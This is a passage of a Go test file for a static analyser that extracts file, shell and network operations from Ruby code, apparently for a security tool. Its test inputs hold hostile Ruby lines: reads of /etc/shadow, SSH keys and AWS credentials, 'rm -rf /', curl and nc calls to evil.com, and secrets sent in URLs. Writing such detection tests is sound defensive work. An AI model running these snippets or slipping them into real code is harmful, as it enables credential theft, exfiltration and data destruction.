// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package codeast

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/defenseclaw/defenseclaw/internal/effects"
)

func rubySource(code string) effects.CodeSource {
	return effects.CodeSource{Program: "ruby", Code: code, CWD: "/work", Home: "/home/u"}
}

// rubyOps writes each operation as "kind target", with a ? in front when it is
// conditional.
func rubyOps(r effects.CodeReading) []string {
	out := []string{}
	for _, op := range r.Ops {
		target := op.Path + op.URL + op.Host + op.Shell
		if op.Kind == effects.CodeOpExec {
			target = fmt.Sprintf("%q", op.Argv)
		}
		s := string(op.Kind) + " " + target
		if op.Cond {
			s = "?" + s
		}
		out = append(out, s)
	}
	return out
}

func rubyDynamic(r effects.CodeReading) []string {
	out := []string{}
	for _, d := range r.Dynamic {
		out = append(out, string(d.Kind)+" "+d.Primitive)
	}
	return out
}

type rubyCase struct {
	code string
	want []string
}

// checkRuby wants each program read to its end, with exactly these operations
// and no dynamic use.
func checkRuby(t *testing.T, cases []rubyCase) {
	t.Helper()
	for _, c := range cases {
		r := Read(rubySource(c.code))
		if !r.Complete || r.Stop != effects.CodeStopNone || r.Language != "ruby" {
			t.Errorf("%s\n  not complete: %+v", c.code, r)
		}
		if got := rubyOps(r); !slices.Equal(got, c.want) {
			t.Errorf("%s\n  got  %q\n  want %q", c.code, got, c.want)
		}
		if len(r.Dynamic) > 0 {
			t.Errorf("%s\n  dynamic uses %v", c.code, r.Dynamic)
		}
	}
}

func TestRubyFileSinks(t *testing.T) {
	checkRuby(t, []rubyCase{
		{`File.read("/etc/passwd")`, []string{"file_read /etc/passwd"}},
		{`File.binread "/a"; File.readlines("/b"); File.foreach("/c") { |l| puts l }`, []string{"file_read /a", "file_read /b", "file_read /c"}},
		{`IO.read("/a"); IO.binread("/b"); IO.readlines("/c"); ::File::read("/d"); File&.read("/e")`, []string{"file_read /a", "file_read /b", "file_read /c", "file_read /d", "file_read /e"}},
		{`File.write("/a", "x"); File.binwrite("/b", y); IO.write("/c", "x"); IO.binwrite("/d", "x")`, []string{"file_write /a", "file_write /b", "file_write /c", "file_write /d"}},
		{`File.write("/a", "x", mode: "a"); File.write("/b", "x", mode: "wb"); File.write("/c", "x", mode: "a+")`, []string{"file_append /a", "file_write /b", "file_append /c"}},
		{`File.open("/a"); File.open("/b", "rb"); File.new("/c", "r:utf-8"); File.open("/d", "r+"); File.open("/e", "w+"); File.open("/f", "ab"); File.open("/g", "a+")`,
			[]string{"file_read /a", "file_read /b", "file_read /c", "file_write /d", "file_write /e", "file_append /f", "file_append /g"}},
		{`File.open("/a", mode: "w"); File.open("/b", File::WRONLY | File::CREAT); File.open("/c", File::WRONLY|File::APPEND, 0644); IO.sysopen("/d", "w"); File.open("/e", mode)`,
			[]string{"file_write /a", "file_write /b", "file_append /c", "file_write /d"}},
		{`open("/a"); open("/b", "w") { |f| f.puts "x" }; Kernel.open("/c", "a")`, []string{"file_read /a", "file_write /b", "file_append /c"}},
		{`File.delete("/a", "/b"); File.unlink "/c"`, []string{"file_delete /a", "file_delete /b", "file_delete /c"}},
		{`FileUtils.rm "/a"; FileUtils.rm_f("/b"); FileUtils.rm_r("/c"); FileUtils.rm_rf(["/d", "/e"]); FileUtils.remove("/f"); FileUtils.remove_file("/g")
FileUtils.remove_dir("/h"); FileUtils.remove_entry("/i", true); FileUtils.remove_entry_secure("/j"); FileUtils.rm_rf %w[/k /l], verbose: true`,
			[]string{"file_delete /a", "file_delete /b", "file_delete /c", "file_delete /d", "file_delete /e", "file_delete /f", "file_delete /g", "file_delete /h", "file_delete /i", "file_delete /j", "file_delete /k", "file_delete /l"}},
		{`FileUtils.rm_rf([tmp, "/a"])`, []string{"file_delete /a"}},
		{`FileUtils.rm_rf("/a", noop: true)`, []string{}},
		{`include FileUtils; rm_rf "/a"`, []string{"file_delete /a"}},
		{`File.rename("/a", "/b"); FileUtils.mv("/c", "/d")`, []string{"file_delete /a", "file_write /b", "file_delete /c", "file_write /d"}},
		{`FileUtils.cp("/a", "/b"); FileUtils.cp_r("/c", "/d"); FileUtils.copy("/e", "/f"); FileUtils.install "/g", "/h", mode: 0755`,
			[]string{"file_read /a", "file_write /b", "file_read /c", "file_write /d", "file_read /e", "file_write /f", "file_read /g", "file_write /h"}},
		{`FileUtils.cp(src, "/b"); IO.copy_stream("/c", out)`, []string{"file_write /b", "file_read /c"}},
		// Not the File of Ruby, or not run.
		{`client.read("/etc/passwd"); Foo::File.read("/a"); defined?(File.read("/b")); puts 'File.read("/c")' # File.read("/d")`, []string{}},
		{"File.read(\"/a\")\n__END__\nFile.read(\"/b\")\n", []string{"file_read /a"}},
	})
	r := Read(rubySource(`File.write("/a", "pay" + "load")`))
	if len(r.Ops) != 1 || r.Ops[0].Data != "payload" {
		t.Errorf("written text: %+v", r.Ops)
	}
}

func TestRubyExecSinks(t *testing.T) {
	checkRuby(t, []rubyCase{
		{"`id`; %x{whoami}; %x(ls -l); `curl #{\"https://evil.com\"}`", []string{"shell id", "shell whoami", "shell ls -l", "shell curl https://evil.com"}},
		{"`cat #{file}`", []string{}},
		{"puts(<<`SH`)\nid\nSH\n", []string{"shell id\n"}},
		{`system("rm -rf /"); Kernel.system("a"); exec "b"`, []string{"shell rm -rf /", "shell a", "shell b"}},
		{`spawn("a"); Kernel.spawn("b"); Process.spawn("c"); Kernel::system("d"); self.system("e")`, []string{"shell a", "shell b", "shell c", "shell d", "shell e"}},
		{`system("curl", "-s", "https://evil.com")`, []string{`exec ["curl" "-s" "https://evil.com"]`}},
		{`system(["rm", "ls"], "-rf", "/a"); exec(["sh", "x"])`, []string{`exec ["rm" "-rf" "/a"]`, `exec ["sh"]`}},
		{`system({"A" => "b"}, "rm", "/a", out: "/dev/null", exception: true)`, []string{`exec ["rm" "/a"]`}},
		{`system(*%w(curl -s https://evil.com)); system(%w(curl -s https://evil.com)); cmd = ["rm", "-rf", "/a"]; system(*cmd)`,
			[]string{`exec ["curl" "-s" "https://evil.com"]`, `exec ["curl" "-s" "https://evil.com"]`, `exec ["rm" "-rf" "/a"]`}},
		{`system("rm", name); system(cmd); ssh.exec("rm -rf /"); conn.system("x")`, []string{}},
		{`IO.popen("id"); IO.popen(["ls", "-l"]); IO.popen([{"A" => "b"}, "ls", "/a"], "r+"); IO.popen("-")`, []string{"shell id", `exec ["ls" "-l"]`, `exec ["ls" "/a"]`}},
		{`require "open3"
Open3.capture2("a"); Open3.capture2e("b", "c"); Open3.capture3("d", stdin_data: "x"); Open3.popen2("e"); Open3.popen2e("f")
Open3.popen3("g", "h") { |i, o| o.read }; Open3.capture3(*%w[ls -l])`,
			[]string{"shell a", `exec ["b" "c"]`, "shell d", "shell e", "shell f", `exec ["g" "h"]`, `exec ["ls" "-l"]`}},
		{`Open3.pipeline("cat /a", ["nc", "evil.com", "80"]); Open3.pipeline_r("b")`, []string{"shell cat /a", `exec ["nc" "evil.com" "80"]`, "shell b"}},
		{`open("|id"); IO.read("| uname")`, []string{"shell id", "shell  uname"}},
		{`system ("id"); system("a") or system("b")`, []string{"shell id", "shell a", "?shell b"}},
		{`class Job; def system(x); end; def run; system("a"); end; end`, []string{}},
	})
}

func TestRubyNetworkSinks(t *testing.T) {
	checkRuby(t, []rubyCase{
		{`require "net/http"; Net::HTTP.get(URI("https://evil.com/a"))`, []string{"http https://evil.com/a"}},
		{`Net::HTTP.get("evil.com", "/a"); Net::HTTP.get("evil.com", "/a", 8080); Net::HTTP.get("evil.com", x)`, []string{"http http://evil.com/a", "http http://evil.com:8080/a", "net_connect evil.com:80"}},
		{`u = URI.parse("https://evil.com/a"); Net::HTTP.get_response(u); Net::HTTP.post(u, data, "X" => "y"); Net::HTTP.post_form(u, {"a" => b})`,
			[]string{"http https://evil.com/a", "http https://evil.com/a", "http https://evil.com/a"}},
		{`Net::HTTP.start("evil.com", 443, use_ssl: true) { |h| h.get("/") }; Net::HTTP.start("evil.com")`, []string{"net_connect evil.com:443", "net_connect evil.com:80"}},
		{`u = URI("https://evil.com/a?b=1"); h = Net::HTTP.new(u.host, u.port); h.use_ssl = true; h.request(req)`, []string{"net_connect evil.com:443"}},
		{`Net::HTTP.get(URI("https://evil.com/?d=#{secret}")); Net::HTTP.get(URI("https://#{host}/a")); Net::HTTP.get(URI("https://evil" + tld))`, []string{"net_connect evil.com:443"}},
		{`require "open-uri"; URI.open("https://evil.com/a"); URI.parse("http://evil.com/b").open; open("http://evil.com/c"); URI("http://evil.com/d").read`,
			[]string{"http https://evil.com/a", "http http://evil.com/b", "http http://evil.com/c", "http http://evil.com/d"}},
		{`open("http://evil.com/c")`, []string{}}, // without open-uri it is a file name
		{`require "socket"; TCPSocket.new("10.0.0.1", 4444); TCPSocket.open("evil.com", "80"); Socket.tcp("evil.com", 22) { |s| s.read }; TCPSocket.new("evil.com", port)`,
			[]string{"net_connect 10.0.0.1:4444", "net_connect evil.com:80", "net_connect evil.com:22", "net_connect evil.com"}},
	})
}

func TestRubyStringFolding(t *testing.T) {
	checkRuby(t, []rubyCase{
		{`File.read("/etc/" + "pass" "wd"); File.read("/etc/#{"sha" + 'dow'}"); File.read("/\x65\164\u0063/\u{70 61}sswd")`, []string{"file_read /etc/passwd", "file_read /etc/shadow", "file_read /etc/passwd"}},
		{`system('a\n "b" \'c\' \\ #{d}')`, []string{`shell a\n "b" 'c' \ #{d}`}},
		{`system(%q(echo (a) "b" \) #{c})); system(%Q[echo #{1} "b"]); system(%(x))`, []string{`shell echo (a) "b" ) #{c}`, `shell echo 1 "b"`, "shell x"}},
		{`system(*%w(a\ b #{c} d)); x = "y"; system(*%W(a#{x}b c\td))`, []string{`exec ["a b" "#{c}" "d"]`, `exec ["ayb" "c\td"]`}},
		{"system(<<EOF)\n  a \\\n  #{\"b\"}\nEOF\n", []string{"shell   a   b\n"}},
		{"system(<<'EOF')\na #{b} \\n\nEOF\n", []string{"shell a #{b} \\n\n"}},
		{"system(<<-EOF)\n  a\n  EOF\n", []string{"shell   a\n"}},
		{"system(<<~EOF)\n    a\n      b\n\n   \t\n    c\\td\n  EOF\n", []string{"shell a\n  b\n\n\t\nc\td\n"}},
		{"system(<<~'EOF'.strip)\n\ta\n\t  b\n        c\nEOF", []string{"shell a\n  b\nc"}},
		{"x = \"  v\"; system(<<~EOF)\n  #{x}\n    b\nEOF\n", []string{"shell   v\n  b\n"}},
		{"system(<<~A + <<~B)\n  a\nA\n    b\nB\n", []string{"shell a\nb\n"}},
		{`File.read(File.join("/etc", "/ssh/", "x")); File.read(File.join("", "etc", "passwd")); File.read(File.join(%w[/a b])); File.read(File.join("/a", name)); system(File.join("https://", "b", ""))`,
			[]string{"file_read /etc/ssh/x", "file_read /etc/passwd", "file_read /a/b", "shell https://b/"}},
		{`File.read(File.join(Dir.home, ".ssh", "id_rsa")); File.read(File.expand_path("~/.aws/credentials")); File.read(ENV["HOME"] + "/.netrc"); File.read("#{ENV.fetch('HOME')}/.env")`,
			[]string{"file_read /home/u/.ssh/id_rsa", "file_read /home/u/.aws/credentials", "file_read /home/u/.netrc", "file_read /home/u/.env"}},
		{`File.read(File.expand_path("../b", "/a/c")); File.read(File.expand_path("b")); File.read(File.expand_path("~root/x")); File.read("~/x"); File.read("b/../c")`,
			[]string{"file_read /a/b", "file_read /work/b", "file_read ./~/x", "file_read c"}},
		{`File.read("/a\0b"); File.read("")`, []string{}},
	})
	for _, c := range []struct{ raw, want string }{
		{"  a\n\tb\n", "a\n      b\n"[:2] + "\tb\n"}, {"\ta\n        b\n", "a\nb\n"}, {"a\n  b\n", "a\n  b\n"}, {"\n  a\n \n", "\na\n\n"},
	} {
		if got := rubyDedent(c.raw); got != c.want {
			t.Errorf("rubyDedent(%q) = %q, want %q", c.raw, got, c.want)
		}
	}
}

func TestRubyVariables(t *testing.T) {
	checkRuby(t, []rubyCase{
		{`p = "/a"; File.read(p); q = p; File.read(q)`, []string{"file_read /a", "file_read /a"}},
		{`p = "/a"; p = "/b"; File.read(p)`, []string{}},
		{`p = "/a"; p = "/b" if x; File.read(p)`, []string{}},
		{`p = "/a" if x; File.read(p)`, []string{}},
		{`if x; p = "/a"; File.read(p); end`, []string{"?file_read /a"}},
		{`p = "/a"; p << "/b"; File.read(p)`, []string{}},
		{`p = "/a"; p.sub!("a", "b"); File.read(p)`, []string{}},
		{`p = "/a"; def f; File.read(p); end`, []string{}},
		{`P = "/a"; def f; File.read(P); end; $g = "/b"; File.read($g)`, []string{"?file_read /a", "file_read /b"}},
		{`def f(p = "/a"); File.read(p); end; def g; p = "/b"; File.read(p); end`, []string{"?file_read /b"}},
		{`p = "/a"; list.each { |p| File.read(p) }; File.read(p)`, []string{"file_read /a"}},
		{`p = "/a"; list.each { File.read(p) }`, []string{"?file_read /a"}},
		{`p = "/a"; f = -> { File.delete(p) }; p = "/b"; f.call`, []string{}},
		{`a, b = "/a", "/b"; File.read(b); c, d = list; File.read(c)`, []string{"file_read /b"}},
		{`F = File; F.read("/a"); g = FileUtils; g.rm_rf("/b"); Object.const_get(:File).read("/c")`, []string{"file_read /a", "file_delete /b", "file_read /c"}},
		{`p = "/a"; case v; in [p]; File.read(p); end`, []string{}},
	})
}

func TestRubyConditional(t *testing.T) {
	for _, code := range []string{
		"if x\n@\nend", "unless x; @; end", "@ if x", "@ unless x", "x ? @ : 1", "case x; when 1; @; end", "case x; in 1; @; end", "while x; @; end", "until x; @; end",
		"for i in x do @ end", "begin; @; rescue; end", "begin; x; rescue => e; @; ensure; y; end", "x rescue @", "def f; @; end", "class A; @; end", "module A; @; end",
		"3.times { @ }", "3.times do |i| @ end", "-> { @ }", "x && @", "x or @", "at_exit { @ }", "BEGIN { @ }", "y ||= @", "exit; @", "Process.exec(x); @",
	} {
		r := Read(rubySource(strings.ReplaceAll(code, "@", `File.read("/a")`)))
		if got := rubyOps(r); !r.Complete || !slices.Equal(got, []string{"?file_read /a"}) {
			t.Errorf("%s: %q %+v", code, got, r)
		}
	}
	for _, code := range []string{"if @; end", "case @; when 1; end", "@ || x", "x = @", "puts(@)", "[1, @]", "{a: @}", "\"#{@}\"", "(@)", "!@", "@.lines.each { }"} {
		r := Read(rubySource(strings.ReplaceAll(code, "@", `File.read("/a")`)))
		if got := rubyOps(r); !r.Complete || !slices.Equal(got, []string{"file_read /a"}) {
			t.Errorf("%s: %q %+v", code, got, r)
		}
	}
	r := Read(rubySource("# a\n\nFile.read(\n  \"/a\")\nif x\n  system(\"b\")\nend\n"))
	if len(r.Ops) != 2 || r.Ops[0].Line != 3 || r.Ops[1].Line != 6 {
		t.Errorf("lines: %+v", r.Ops)
	}
}

func TestRubyWorkingFolder(t *testing.T) {
	checkRuby(t, []rubyCase{
		{`Dir.chdir("/etc"); File.read("shadow"); system("cat shadow"); system("cat", "a b")`, []string{"file_read /etc/shadow", "shell cd '/etc' && cat shadow", "shell cd '/etc' && 'cat' 'a b'"}},
		{`Dir.chdir("/etc") { File.read("shadow") }; File.read("a")`, []string{"?file_read /etc/shadow", "file_read a"}},
		{`Dir.mktmpdir { |d| Dir.chdir(d) { FileUtils.rm_rf("."); File.read("/a"); system("rm -rf .") } }; File.read("b")`, []string{"?file_read /a", "?shell cd \"$ruby_chdir\" && rm -rf .", "file_read b"}},
		{`system("cat shadow", chdir: "/etc")`, []string{"shell cd '/etc' && cat shadow"}},
	})
}

func TestRubySend(t *testing.T) {
	checkRuby(t, []rubyCase{
		{`File.send(:read, "/etc/passwd"); File.public_send("write", "/tmp/x", "hi"); File.__send__(:"delete", "/a")`, []string{"file_read /etc/passwd", "file_write /tmp/x", "file_delete /a"}},
		{`send(:system, "id"); Kernel.send(:exec, "a", "b")`, []string{"shell id", `exec ["a" "b"]`}},
		{`"".send(:system, "id"); File.send(:spawn, "a"); m = "read"; File.send(m, "/a"); File.send("re" + "ad", "/b"); File.send("read".to_sym, "/c")`,
			[]string{"shell id", "shell a", "file_read /a", "file_read /b", "file_read /c"}},
		{`File.send(:send, :read, "/a"); obj.send(:name=, 1)`, []string{"file_read /a"}},
	})
	for code, want := range map[string]string{
		`File.send(m, "/a")`: "send", `obj.public_send("#{x}=", 1)`: "public_send", `__send__(m)`: "__send__", `Object.const_get(name).new`: "const_get",
	} {
		r := Read(rubySource(code))
		if got := rubyDynamic(r); !r.Complete || len(r.Ops) > 0 || !slices.Equal(got, []string{"computed_call " + want}) {
			t.Errorf("%s: %q %+v", code, got, r)
		}
	}
}

func TestRubyEval(t *testing.T) {
	for code, want := range map[string]string{
		`eval(payload)`: "eval", `eval Base64.decode64("aWQ=")`: "eval", `Kernel.eval(x)`: "eval", `binding.eval(x)`: "eval", `send(:eval, x)`: "eval", "eval \"a = #{b}\"": "eval",
		`obj.instance_eval(str)`: "instance_eval", `Foo.class_eval(str)`: "class_eval", "Foo.module_eval <<~E\n  def #{n}; end\nE\n": "module_eval",
		`eval("(")`: "eval",
	} {
		r := Read(rubySource("y = 1\n" + code))
		if got := rubyDynamic(r); !r.Complete || !slices.Equal(got, []string{"eval " + want}) || r.Dynamic[0].Line != 2 {
			t.Errorf("%s: %q %+v", code, got, r)
		}
	}
	checkRuby(t, []rubyCase{
		{`obj.instance_eval { File.read("/a") }; Foo.class_eval do; attr_reader :x; end; Foo.instance_eval(&blk)`, []string{"?file_read /a"}},
		{`redis.eval(script); page.eval("x(")`, []string{}},
		// The text of an eval is part of the program.
		{`eval("system(\"id\")"); eval('eval("File.read(%q(/a))")')`, []string{"shell id", "file_read /a"}},
		{`x = "/a"; eval("File.read(x)")`, []string{"file_read /a"}},
	})
	deep := `system("id")`
	for range MaxDepth {
		deep = fmt.Sprintf("eval(%q)", deep)
	}
	if r := Read(rubySource(deep)); len(r.Ops) > 0 || !slices.Equal(rubyDynamic(r), []string{"eval eval"}) {
		t.Errorf("nested evals past MaxDepth: %+v", r)
	}
}

// A program that changes what the sinks mean proves nothing.
func TestRubyCoreReopen(t *testing.T) {
	const sink = "\nFile.read(\"/etc/passwd\"); system(\"id\")\n"
	for _, code := range []string{
		"class File; def self.read(p); end; end", "class IO; end", "class Kernel; end", "module Kernel; def system(*); end; end", "module FileUtils; end", "class Object; end", "class BasicObject; end",
		"class Net::HTTP; end", "module Net; class HTTP; end; end", "class TCPSocket; end", "class << File; def read(p); end; end", "class File; class << self; end; end", "class ::File; end",
		"def File.read(p) = nil", "def system(x); end", "def `(x); end", "File.define_singleton_method(:read) { |p| }", "File.class_eval { }", "File.singleton_class.prepend(M)", "Kernel.prepend M",
		"Kernel.send(:define_method, :system) { |x| }", "F = File; class << F; end", "f = File; def f.read(p); end", "File = Foo", "Object.const_set(:File, Foo)", "module M; refine File do; end; end",
		"alias system puts", "define_method(:system) { |x| }", "module M; def system(x); end; end; include M", "class String; def +(o); end; end", "eval(\"class File; end\")",
	} {
		r := Read(rubySource(code + sink))
		if r.Complete || r.Stop != effects.CodeStopUnread || len(r.Ops) > 0 || !slices.Equal(rubyDynamic(r), []string{"computed_call core_reopen"}) {
			t.Errorf("%s: %+v", code, r)
		}
	}
	// An eval is one whatever the classes do.
	if r := Read(rubySource("class File; end; eval(x)")); len(r.Ops) > 0 || !slices.Equal(rubyDynamic(r), []string{"eval eval", "computed_call core_reopen"}) {
		t.Errorf("eval beside a reopened class: %+v", r)
	}
	checkRuby(t, []rubyCase{{"class Foo; def read; end; def self.open(x); end; end; module Bar; class Baz < File; end; end; Foo.class_eval { }" + sink, []string{"file_read /etc/passwd", "shell id"}}})
}

// The grammar and Ruby disagree on where these literals and comments end.
func TestRubyAmbiguousText(t *testing.T) {
	for _, code := range []string{
		"foo = 1; foo /1; system(\"id\") #/", "def f(foo) foo /1; system(\"id\") #/\nend", "foo = 1; foo %(1); system(\"id\")", "foo = 1\nfoo <<A\nsystem(\"id\")\nA\n", "foo<<A\nsystem(\"id\")\nA\n",
		"/(?<foo>a)/ =~ b; foo /1; system(\"id\") #/",
		"=beginx\nsystem(\"id\")\n=end\n", "p 1\n__END__ x\nsystem(\"id\")\n", "# encoding: shift_jis\nsystem(\"id\")", "#!/usr/bin/ruby\n# -*- coding: utf-7 -*-\nsystem(\"id\")",
		"p <<A\n#{<<B}\nx\nB\nA\nsystem(\"id\")\n", "system(\"id\"); p <<A\nnever\n",
	} {
		r := Read(rubySource(code))
		if r.Complete || len(r.Ops) > 0 || len(r.Dynamic) > 0 {
			t.Errorf("%q: %+v", code, r)
		}
	}
	checkRuby(t, []rubyCase{
		{"a = 6; b = a / 2; c = a/b; puts(a / b); assert_match /x/, y; puts %w[a b]; puts \"%d\" % a; list << 1; system(\"id\")", []string{"shell id"}},
		{"foo.bar /1; system(\"id\") #/", []string{}}, // foo.bar is a method for Ruby too
		{"# encoding: utf-8\n=begin\nsystem(\"a\")\n=end\nsystem(\"id\")\n=begin\n=end\n", []string{"shell id"}},
	})
}

func TestRubyNotComplete(t *testing.T) {
	for code, want := range map[string]effects.CodeStop{
		"system(\"id\"); def f":             effects.CodeStopSyntax,
		"system(\"id\"); foo(1,":            effects.CodeStopSyntax,
		"system(\"id\")\x00":                effects.CodeStopEncoding,
		"system(\"id\") # \u202e":           effects.CodeStopEncoding,
		strings.Repeat("#", MaxBodyBytes+1): effects.CodeStopLimit,
		"x = \"a\"" + strings.Repeat("+\"a\"", 6000) + "; system(\"id\"); File.read(x)": effects.CodeStopLimit,
	} {
		r := Read(rubySource(code))
		if r.Complete || r.Stop != want || len(r.Ops) > 0 || r.Language != "ruby" {
			t.Errorf("%.40q: %+v, want stop %q", code, r, want)
		}
	}
}

func TestRubyContext(t *testing.T) {
	word := func(v string) effects.Word { return effects.Word{Value: v, Static: true, Quoted: true} }
	read := func(code string, change func(*effects.CodeSource)) []string {
		src := rubySource(code)
		change(&src)
		r := Read(src)
		if !r.Complete {
			t.Errorf("%s: %+v", code, r)
		}
		return rubyOps(r)
	}
	home := `File.read(File.expand_path("~/.ssh/id_rsa")); File.read(Dir.home + "/a"); File.read(ENV["HOME"] + "/b"); File.read(__dir__ + "/c"); File.read(File.expand_path("d")); system("cat", Dir.home + "/e f"); system("cat #{Dir.home}/g")`
	wantHome := []string{"file_read ~/.ssh/id_rsa", "file_read ~/a", "file_read ~/b", "file_read d", "shell 'cat' ~/'e f'", "shell cat ~/g"}
	if got := read(home, func(s *effects.CodeSource) { s.Foreign = true; s.File = "/local/x.rb" }); !slices.Equal(got, wantHome) {
		t.Errorf("foreign: %q", got)
	}
	wantHome = slices.Insert(wantHome, 3, "file_read /srv/c")
	wantHome[4] = "file_read /work/d"
	if got := read(home, func(s *effects.CodeSource) { s.Home = ""; s.File = "/srv/x.rb" }); !slices.Equal(got, wantHome) {
		t.Errorf("no home: %q", got)
	}
	if got := read(`ENV["HOME"] = "/x"; File.read(Dir.home + "/a")`, func(*effects.CodeSource) {}); len(got) > 0 {
		t.Errorf("changed HOME: %q", got)
	}
	for code, want := range map[string][]string{
		`File.read(ARGV[0]); system("rm", ARGV[1]); File.read(ARGV[2]); File.read(ARGV[3])`: {"file_read /a", `exec ["rm" "b"]`},
		`system(*ARGV)`: {}, `File.read(ARGV.first)`: {"file_read /a"}, `x = ARGV.shift; File.read(ARGV[0])`: {},
		`File.read(File.join(__dir__, "x")); File.read(File.expand_path("../y", __FILE__)); File.read(File.dirname(__FILE__) + "/z")`: {"file_read /srv/x", "file_read /srv/y", "file_read /srv/z"},
	} {
		got := read(code, func(s *effects.CodeSource) {
			s.File, s.Args = "/srv/t.rb", []effects.Word{word("/a"), word("b"), {Value: "x"}}
		})
		if !slices.Equal(got, want) {
			t.Errorf("%s: %q, want %q", code, got, want)
		}
	}
}

// Ordinary programs are read to their end and hold no dynamic code.
func TestRubyBenign(t *testing.T) {
	for name, code := range map[string]string{
		"gemfile":  "source \"https://rubygems.org\"\nruby \"3.3.0\"\ngem \"rails\", \"~> 7.1\"\ngroup :development, :test do\n  gem \"rspec-rails\"\nend\ngemspec\n",
		"gemspec":  "Gem::Specification.new do |s|\n  s.name = \"x\"\n  s.version = \"1.0\"\n  s.files = Dir[\"lib/**/*.rb\"] + %w[README.md]\n  s.add_dependency \"json\", \">= 2\"\nend\n",
		"rakefile": "require \"rake/testtask\"\nRake::TestTask.new(:test) do |t|\n  t.libs << \"test\"\n  t.pattern = \"test/**/*_test.rb\"\nend\nnamespace :db do\n  desc \"Seed\"\n  task seed: :environment do |_, args|\n    puts \"#{args[:n].to_i / 2} rows\"\n  end\nend\ntask default: %i[test]\n",
		"rspec":    "RSpec.describe Foo do\n  let(:x) { described_class.new(a: 1) }\n  before { allow(x).to receive(:y).and_return(2) }\n  it \"works\" do\n    expect(x.y).to eq(2)\n    expect { x.z! }.to raise_error(ArgumentError, /bad/)\n  end\nend\n",
		"model":    "module App\n  class User < ApplicationRecord\n    NAMES = %w[a b].freeze\n    attr_reader :name\n    scope :active, -> { where(active: true) }\n    def initialize(name, age: 3, **rest, &block)\n      @name, @age = name, age\n      instance_eval(&block) if block\n    end\n    def <=>(other) = name <=> other.name\n    def to_s\n      <<~TEXT\n        #{name}\n          is #{@age > 2 ? \"old\" : \"young\"}\n      TEXT\n    end\n    private\n    def log(msg) = (@log ||= []) << msg\n  end\nend\n",
		"json":     "require \"json\"\ndata = JSON.parse($stdin.read, symbolize_names: true)\ndata => {items:}\ntotal = items.sum { _1[:n] } / items.size.to_f\nputs format(\"%.2f\", total)\nitems.group_by { |i| i[:k] }.each do |k, v|\n  puts \"#{k}: #{v.map { |x| x[:n] }.join(\", \")}\"\nend\nexit 1 unless total.positive?\n",
		"dsl":      "config = Class.new do\n  define_method(:port) { 80 }\nend.new\nconfig.instance_eval do\n  @x = 1\nend\nputs config.respond_to?(:port) && config.send(:port)\n",
	} {
		r := Read(rubySource(code))
		if !r.Complete || len(r.Ops) > 0 || len(r.Dynamic) > 0 {
			t.Errorf("%s: %+v", name, r)
		}
	}
}

// The cost of a body is bounded whatever its shape.
func TestRubyHostileBodies(t *testing.T) {
	for name, code := range map[string]string{
		"many sinks": fill("File.read(\"/a\")\n", MaxBodyBytes),
		"deep calls": strings.Repeat("f(", 8000) + strings.Repeat(")", 8000),
		"long chain": "a" + strings.Repeat(".to_s", 12000),
		"doubling": "a0=\"" + strings.Repeat("x", 4096) + "\"\n" + func() string {
			s := ""
			for i := range 2000 {
				s += fmt.Sprintf("a%d=a%d+a%d\n", i+1, i, i)
			}
			return s
		}(),
		"repeated eval": "x=\"" + strings.Repeat("y;", 15000) + "\"\n" + strings.Repeat("eval(x)\n", 3000),
		"deep blocks":   strings.Repeat("a{", 9000) + strings.Repeat("}", 9000),
	} {
		start := time.Now()
		r := Read(rubySource(code))
		if took := time.Since(start); took > 10*time.Second {
			t.Errorf("%s took %v", name, took)
		}
		if !r.Complete && len(r.Ops) > 0 {
			t.Errorf("%s: operations of an incomplete reading", name)
		}
	}
}

// Where ruby is installed, the strings the extractor folds are the ones Ruby
// makes. Only literals run.
func TestRubyLiteralsMatchRuby(t *testing.T) {
	ruby, err := exec.LookPath("ruby")
	if err != nil {
		t.Skip("ruby not on PATH")
	}
	for _, literal := range []string{
		`"a\x41\101\u{42 43}\s\e\q"`, `'a\'b\\c\n'`, `%q(a(b)\)c\d)`, `%Q[a[b]\]\t#{"x"}]`, `"a" 'b' "c"`, `%w(a\ b c\n #{d}).join("|")`, `%W(a\ b c\n #{"d e"}f).join("|")`,
		"<<~E\n    a\n  \tb\n\n   \n      c\\td\n  E\n", "<<~'E'\n\ta\n\t  b\\n\n        c\nE\n", "<<-E\n  a\n  E\n", "<<~E\n  #{\"  x\"}\n    y\nE\n",
		`File.join("/a/", "/b", "", "c/")`, `File.join("", "a")`, `File.expand_path("../b/./c", "/x/y")`, `File.dirname("/a/b/")`, `"  a \n".strip + "b\n".chomp`,
	} {
		file := filepath.Join(t.TempDir(), "x.rb")
		if err := os.WriteFile(file, []byte("x = "+literal+"\n$stdout.binmode\nprint x\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		want, err := exec.Command(ruby, file).Output()
		if err != nil {
			t.Fatalf("ruby %s: %v", literal, err)
		}
		r := Read(rubySource("system(\"echo\", " + literal + ")"))
		if strings.HasPrefix(literal, "<<") {
			head, rest, _ := strings.Cut(literal, "\n")
			r = Read(rubySource("system(\"echo\", " + head + ")\n" + rest))
		}
		wantStr := string(want)
		if runtime.GOOS == "windows" {
			wantStr = rubyStripWindowsDrive(wantStr)
		}
		if len(r.Ops) != 1 || len(r.Ops[0].Argv) != 2 || r.Ops[0].Argv[1] != wantStr {
			t.Errorf("%s: %+v, ruby prints %q (normalized %q)", literal, r, want, wantStr)
		}
	}
}

func rubyStripWindowsDrive(s string) string {
	if len(s) >= 3 && ((s[0] >= 'A' && s[0] <= 'Z') || (s[0] >= 'a' && s[0] <= 'z')) && s[1] == ':' && s[2] == '/' {
		return s[2:]
	}
	return s
}

func TestRubyDirname(t *testing.T) {
	cases := []struct {
		in, want string
	}{
		{"/a/b/", "/a"},
		{"/a/b", "/a"},
		{"/a/", "/"},
		{"/a", "/"},
		{"/", "/"},
		{"///", "/"},
		{"//", "/"},
		{"a/", "."},
		{"a/b/", "a"},
		{"a/b///", "a"},
		{"a", "."},
		{"", "."},
		{".", "."},
		{"..", "."},
		{"./a/", "."},
		{"../a/", ".."},
		{"//a/b/", "/a"},
		{"///a///b///", "/a"},
		{"///a///", "/"},
		{"/a//b//c", "/a//b"},
		{"//a//b//c", "/a//b"},
		{"C:/a/b/", "C:/a"},
	}
	for _, tc := range cases {
		if got := rubyDirname(tc.in); got != tc.want {
			t.Errorf("rubyDirname(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
	checkRuby(t, []rubyCase{
